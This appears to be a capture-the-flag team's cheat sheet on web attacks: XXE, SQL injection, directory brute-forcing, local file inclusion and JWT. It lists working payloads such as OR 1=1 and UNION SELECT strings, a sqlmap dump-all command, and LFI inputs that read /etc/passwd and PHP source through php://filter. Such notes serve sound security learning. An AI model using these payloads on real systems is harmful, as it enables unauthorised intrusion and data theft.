Common Web Attack Vectors
- XXE (XML external entity) injection
- SQL injection
- Directory Traversal
- Local File Inclusion

Useful Tools
- [Burp Suite](https://portswigger.net/burp): capture, edit and repeat web calls


# XXE Injection

Resources:
- https://portswigger.net/web-security/xxe
- https://github.com/EdOverflow/bugbounty-cheatsheet/blob/master/cheatsheets/xxe.md
- https://github.com/ONsec-Lab/scripts/blob/master/xxe-ftp-server.rb : xxe-ftp-server

Types of XXE Attacks
- Retrieving files
- SSRF Attacks
- Blind XXE to exfiltrate Data out of Band
- Blind XXE to retrieve data via error message

Examples:
- [M0lecon 2020: Sky generator](https://youtu.be/dznJXW_w5Y8)

# SQL Injection

Resources:
- https://portswigger.net/web-security/sql-injection
- [sqlmap](http://sqlmap.org)

Common Injection Patterns:
- `+OR+1=1`: dumps everything from query
- `+UNION+SELECT+1,+2,+3,table_name,column_name+FROM+information_schema.columns`: union with other tables of different number of columns

```bash
python sqlmap.py -o -u "http://web1.cybercastors.com:14435/search" --data "id=1" --cookie="client=3123248" --dump-all
```

# Directory Traversal

Bruteforce directories in web

Resources:
- https://github.com/OJ/gobuster/releases Gobuster is better than dirbuster

```bash
gobuster dir -u url -w /usr/share/wordlists/
```

For a wordlist, one can use `directory-list-2.3-medium.txt` in our library.

# Local File Inclusion

```
https://example.com/?module=/etc/passwd
```

PHP: `php://filter/convert.base64-encode/resource=index`

# JWT
Make your own JSON Web Key: https://mkjwk.org/
